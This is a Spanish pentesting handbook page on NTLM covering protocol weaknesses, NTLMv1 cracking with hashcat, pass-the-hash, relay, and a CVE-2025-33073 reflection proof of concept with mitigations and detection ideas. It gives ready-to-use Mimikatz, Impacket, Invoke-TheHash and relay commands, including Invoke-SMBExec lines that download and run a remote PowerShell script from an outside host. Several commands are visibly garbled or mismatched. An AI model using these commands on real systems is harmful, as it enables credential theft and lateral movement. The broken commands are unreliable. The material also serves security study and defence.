# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Información básica

En entornos donde **Windows XP y Server 2003** están en uso, se utilizan hashes LM (Lan Manager), aunque es ampliamente conocido que pueden verse comprometidos fácilmente. Un hash LM concreto, `AAD3B435B51404EEAAD3B435B51404EE`, indica que LM no se utiliza; representa el hash de una cadena vacía.

De forma predeterminada, el protocolo de autenticación **Kerberos** es el método principal utilizado. NTLM (NT LAN Manager) interviene en circunstancias específicas: cuando no hay Active Directory, el dominio no existe, Kerberos no funciona debido a una configuración incorrecta o se intenta establecer una conexión mediante una dirección IP en lugar de un nombre de host válido.

La presencia del encabezado **"NTLMSSP"** en los paquetes de red indica un proceso de autenticación NTLM.

La compatibilidad con los protocolos de autenticación LM, NTLMv1 y NTLMv2 la proporciona una DLL específica ubicada en `%windir%\Windows\System32\msv1\_0.dll`.

**Puntos clave**:

- Los hashes LM son vulnerables, y un hash LM vacío (`AAD3B435B51404EEAAD3B435B51404EE`) indica que no se utiliza.
- Kerberos es el método de autenticación predeterminado; NTLM solo se utiliza en determinadas condiciones.
- Los paquetes de autenticación NTLM se identifican por el encabezado «NTLMSSP».
- Los protocolos LM, NTLMv1 y NTLMv2 son compatibles con el archivo del sistema `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 y NTLMv2

Puedes comprobar y configurar qué protocolo se utilizará:

### <span class="translation-source-anchor" id="gui"></span>Interfaz gráfica

Ejecuta _secpol.msc_ -> Directivas locales -> Opciones de seguridad -> Seguridad de red: nivel de autenticación de LAN Manager. Hay 6 niveles (del 0 al 5).

![LM, NTLMv1 y NTLMv2 - Interfaz gráfica: Ejecuta secpol.msc - Directivas locales - Opciones de seguridad - Seguridad de red: nivel de autenticación de LAN Manager. Hay 6 niveles (del 0 al 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Registro

Esto establecerá el nivel 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Valores posibles:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Esquema básico de autenticación de dominio NTLM

1. El **usuario** introduce sus **credenciales**
2. La máquina cliente **envía una solicitud de autenticación** enviando el **nombre de dominio** y el **nombre de usuario**
3. El **servidor** envía el **desafío**
4. El **cliente cifra** el **desafío** usando como clave el hash de la contraseña y lo envía como respuesta
5. El **servidor envía** al **controlador de dominio** el **nombre del dominio, el nombre de usuario, el desafío y la respuesta**. Si **no hay** un Active Directory configurado o el nombre del dominio coincide con el nombre del servidor, las credenciales se **comprueban localmente**.
6. El **controlador de dominio comprueba si todo es correcto** y envía la información al servidor

El **servidor** y el **controlador de dominio** pueden crear un **canal seguro** mediante el servidor **Netlogon** , ya que el controlador de dominio conoce la contraseña del servidor (está dentro de la base de datos **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Esquema de autenticación NTLM local

La autenticación es como la mencionada **anteriormente, pero** el **servidor** conoce el **hash del usuario** que intenta autenticarse, almacenado en el archivo **SAM** . Así que, en vez de preguntar al controlador de dominio, el **servidor comprobará por sí mismo** si el usuario puede autenticarse.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Desafío NTLMv1

La **longitud del desafío es de 8 bytes** y la **respuesta tiene una longitud de 24 bytes** .

El **hash NT (16 bytes)** se divide en **3 partes de 7 bytes cada una** (7B + 7B + (2B+0x00\*5)): la **última parte se rellena con ceros**. Luego, el **desafío** se **cifra por separado** con cada parte y los bytes cifrados **resultantes** se **unen**. Total: 8B + 8B + 8B = 24 bytes.

**Problemas**:

- Falta de **aleatoriedad**
- Las 3 partes pueden **atacarse por separado** para encontrar el hash NT
- **DES se puede descifrar**
- La tercera clave siempre está compuesta por **5 ceros**.
- Dado el **mismo desafío** , la **respuesta** será la **misma**. Así, puedes enviar a la víctima como **desafío** la cadena "**1122334455667788**" y atacar la respuesta mediante **tablas rainbow precalculadas**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Ataque NTLMv1

La delegación sin restricciones es menos común en los entornos modernos, pero todavía se puede abusar de un **servicio de cola de impresión** accesible para obligar a un host de este tipo a autenticarse.

Podrías abusar de algunas credenciales o sesiones que ya tengas en AD para **pedirle a la impresora que se autentique** contra algún **host bajo tu control**. Luego, usando `metasploit auxiliary/server/capture/smb` o `responder`, puedes **establecer el desafío de autenticación en 1122334455667788**, capturar el intento de autenticación y, si se realizó mediante **NTLMv1** , podrás **descifrarlo**.\
Si estás usando `responder`, podrías intentar **usar la opción `--lm`** para intentar **degradar** la **autenticación**.\
_Ten en cuenta que, para esta técnica, la autenticación debe realizarse mediante NTLMv1 (NTLMv2 no es válido)._

Recuerda que la impresora usará la cuenta del equipo durante la autenticación, y las cuentas de equipo utilizan **contraseñas largas y aleatorias** que **probablemente no podrás descifrar** con **diccionarios** comunes. Pero la autenticación **NTLMv1** **usa DES** ([más información aquí](#ntlmv1-challenge)), así que, usando algunos servicios dedicados especialmente a descifrar DES, podrás descifrarla (podrías usar [https://crack.sh/](https://crack.sh) o [https://ntlmv1.com/](https://ntlmv1.com), por ejemplo).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Ataque NTLMv1 con hashcat

NTLMv1 también puede atacarse con [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), que convierte los mensajes NTLMv1 capturados a formatos adecuados para Hashcat.<sup>[[1]](#references)</sup>

El comando

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

mostraría lo siguiente:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Crea un archivo con el contenido de:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Ejecuta hashcat (lo mejor es distribuir la tarea mediante una herramienta como hashtopolis), ya que, de lo contrario, tardará varios días.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

En este caso sabemos que la contraseña es password, así que haremos trampa para la demostración:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Ahora tenemos que usar hashcat-utilities para convertir las claves DES descifradas en partes del hash NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Por último, la última parte:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Combínalas:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Desafío NTLMv2

**La longitud del desafío es de 8 bytes** y **se envían 2 respuestas**: una tiene **24 bytes** de longitud y la longitud de la **otra** es **variable**.

**La primera respuesta** se crea cifrando con **HMAC_MD5** la **cadena** compuesta por **el cliente y el dominio** , y usando como **clave** el **hash MD4** del **hash NT**. Luego, el **resultado** se usará como **clave** para cifrar el **desafío** con **HMAC_MD5** . A esto se **añadirá un desafío del cliente de 8 bytes**. Total: 24 B.

**La segunda respuesta** se crea usando **varios valores** (un nuevo desafío del cliente, una **marca de tiempo** para evitar **ataques de repetición**...)

Si tienes un **PCAP que contiene un intercambio de autenticación exitoso**, extrae el dominio, el nombre de usuario, el desafío del servidor y la respuesta NTLMv2, da a la captura el formato de Hashcat y usa el modo `5600` para intentar recuperar la contraseña. La guía práctica archivada conserva el procedimiento de extracción de campos de paquetes, mientras que los ejemplos de Hashcat definen el formato aceptado actualmente.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Pasar el hash

**Una vez que tengas el hash de la víctima**, puedes usarlo para **suplantar su identidad** .\
Necesitas usar una **herramienta** que **realice** la **autenticación NTLM usando** ese **hash**, **o** puedes crear un nuevo **sessionlogon** e **inyectar** ese **hash** dentro de **LSASS**, para que, cuando se **realice cualquier autenticación NTLM**, se **use ese hash.** Esto último es lo que hace mimikatz.

**Recuerda que también puedes realizar ataques Pass-the-Hash con cuentas de equipo.**

### **Mimikatz**

**Debe ejecutarse como administrador**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Esto inicia un proceso con el usuario local actual, mientras que LSASS asocia las credenciales proporcionadas con su inicio de sesión de red saliente. Luego puedes acceder a los recursos de red como el usuario proporcionado, de forma similar a `runas /netonly`, sin conocer la contraseña en texto plano.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash desde Linux

Puedes obtener ejecución de código en equipos Windows usando Pass-the-Hash desde Linux.\
[**Consulta ejemplos prácticos de ejecución de Pass-the-Hash con Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Herramientas compiladas de Impacket para Windows

Puedes descargar[ aquí los binarios de Impacket para Windows](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (En este caso, debes especificar un comando; cmd.exe y powershell.exe no sirven para obtener un shell interactivo)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Hay varios binarios más de Impacket...

### Invoke-TheHash

Puedes obtener los scripts de PowerShell aquí: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Esta función combina los modos anteriores. Puedes indicar **varios hosts**, excluir los destinos seleccionados y elegir _SMBExec, WMIExec, SMBClient,_ o _SMBEnum_. Si selecciona **SMBExec** o **WMIExec** sin un parámetro _**Command**_ , solo comprueba si tiene permisos suficientes.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: pasar el hash](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Editor de credenciales de Windows (WCE)

**Debe ejecutarse como administrador**

Esta herramienta hace lo mismo que mimikatz (modifica la memoria de LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Ejecución remota manual de Windows con nombre de usuario y contraseña


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Extracción de credenciales de un host de Windows

Para obtener más información, consulte [**Robo de credenciales de Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Ataque de monólogo interno

El ataque de monólogo interno es una técnica sigilosa de extracción de credenciales que permite a un atacante obtener hashes NTLM de la máquina de una víctima **sin interactuar directamente con el proceso LSASS**. A diferencia de Mimikatz, que lee los hashes directamente de la memoria y suele ser bloqueado por las soluciones de seguridad de endpoints o Credential Guard, este ataque aprovecha **llamadas locales al paquete de autenticación NTLM (MSV1_0) mediante la interfaz del proveedor de soporte de seguridad (SSPI)**. Primero, el atacante **degrada la configuración de NTLM** (por ejemplo, LMCompatibilityLevel, NTLMMinClientSec y RestrictSendingNTLMTraffic) para garantizar que se permita NetNTLMv1. Luego suplanta los tokens de usuario existentes obtenidos de los procesos en ejecución y activa la autenticación NTLM localmente para generar respuestas NetNTLMv1 mediante un desafío conocido.<sup>[[4]](#references)</sup>

Tras capturar estas respuestas NetNTLMv1, el atacante puede recuperar rápidamente los hashes NTLM originales usando **tablas rainbow precalculadas**, lo que permite realizar más ataques Pass-the-Hash para el movimiento lateral. Fundamentalmente, el ataque de monólogo interno sigue siendo sigiloso porque no genera tráfico de red, inyecta código ni provoca volcados directos de memoria, por lo que es más difícil de detectar para los defensores que los métodos tradicionales, como Mimikatz.

Si NetNTLMv1 no se acepta debido a políticas de seguridad obligatorias, es posible que el atacante no logre obtener una respuesta NetNTLMv1.

Para abordar este caso, se actualizó la herramienta Internal Monologue: ahora obtiene dinámicamente un token de servidor mediante `AcceptSecurityContext()` para poder **capturar respuestas NetNTLMv2** si NetNTLMv1 falla. Aunque NetNTLMv2 es mucho más difícil de descifrar, sigue abriendo la posibilidad de ataques de retransmisión o de fuerza bruta sin conexión en casos limitados.

El PoC se encuentra en **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Retransmisión NTLM y Responder

**Lea aquí una guía más detallada sobre cómo realizar esos ataques:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Analizar desafíos NTLM de una captura de red

**Puede usar** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>*Reflexión* de NTLM y Kerberos mediante SPN serializados (CVE-2025-33073)

Windows incluye varias mitigaciones que intentan impedir los ataques de *reflexión* , en los que una autenticación NTLM (o Kerberos) originada en un host se retransmite al **mismo** host para obtener privilegios de SYSTEM.  

Microsoft rompió la mayoría de las cadenas públicas con MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) y parches posteriores, sin embargo, **CVE-2025-33073** demuestra que aún se pueden eludir las protecciones aprovechando la forma en que el **cliente SMB trunca los nombres de entidad de servicio (SPN)** que contienen información de destino *serializada* (marshalled).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Resumen del fallo
1. Un atacante registra un **registro A de DNS** cuya etiqueta codifica un SPN serializado; por ejemplo:
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Se induce a la víctima a autenticarse en ese nombre de host (PetitPotam, DFSCoerce, etc.).
3. Cuando el cliente SMB pasa la cadena de destino `cifs/srv11UWhRCAAAAA…` a `lsasrv!LsapCheckMarshalledTargetInfo`, la llamada a `CredUnmarshalTargetInfo` **elimina** el blob serializado, dejando **`cifs/srv1`**.
4. Ahora `msv1_0!SspIsTargetLocalhost` (o el equivalente de Kerberos) considera que el destino es *localhost* porque el nombre corto del host coincide con el nombre del equipo (`SRV1`).
5. En consecuencia, el servidor establece `NTLMSSP_NEGOTIATE_LOCAL_CALL` e inyecta el **token de acceso SYSTEM de LSASS** en el contexto (en Kerberos se crea una clave de sub sesión marcada como SYSTEM).
6. Al retransmitir esa autenticación con `ntlmrelayx.py` **o** `krbrelayx.py`, se obtienen privilegios SYSTEM completos en el mismo host.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Prueba de concepto rápida
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Parche y mitigaciones
* El parche KB para **CVE-2025-33073** añade una comprobación en `mrxsmb.sys::SmbCeCreateSrvCall` que bloquea cualquier conexión SMB cuyo destino contenga información serializada (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Exija **firmas SMB** en los destinos de retransmisión SMB. Para otros destinos, evalúe los requisitos de firma propios del protocolo o de Protección extendida, así como el nivel de parches; las firmas SMB por sí solas no determinan si es posible una retransmisión de WinRM por HTTPS.
* Supervise los registros DNS que se parezcan a `*<base64>...*` y bloquee los vectores de coerción (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Ideas para la detección
* Capturas de red con `NTLMSSP_NEGOTIATE_LOCAL_CALL` en las que la IP del cliente ≠ la IP del servidor.
* Solicitud AP-REQ de Kerberos que contiene una clave de sub sesión y un principal de cliente igual al nombre de host.
* Inicios de sesión SYSTEM de los eventos 4624/4648 de Windows seguidos inmediatamente de escrituras SMB remotas desde el mismo host.<sup>[[5]](#references)</sup>

Un nombre DNS serializado con información de destino también puede dirigir una autenticación inducida hacia un atacante para una **retransmisión entre protocolos** a un punto de inscripción web de AD CS. Este es un resultado distinto de la reflexión en el mismo host: las [condiciones de inscripción ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), los permisos de escritura en DNS, una vía de coerción y el nivel de parches del destino deben evaluarse de forma independiente.

Para conocer la variante de reflexión local de **marzo de 2026** , que aprovecha **puertos SMB arbitrarios** y la **reutilización de conexiones TCP** para alcanzar `NT AUTHORITY\SYSTEM`, consulte:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias
- [1] [evilmog/ntlmv1-multi – multiherramienta NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashes de ejemplo de Hashcat – NetNTLMv2 (modo 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash: utilidades de Pass the Hash en PowerShell](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Ataque de monólogo interno: recuperar hashes NTLM sin tocar LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [La reflexión NTLM ha muerto, larga vida a la reflexión NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Descifrar un hash NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
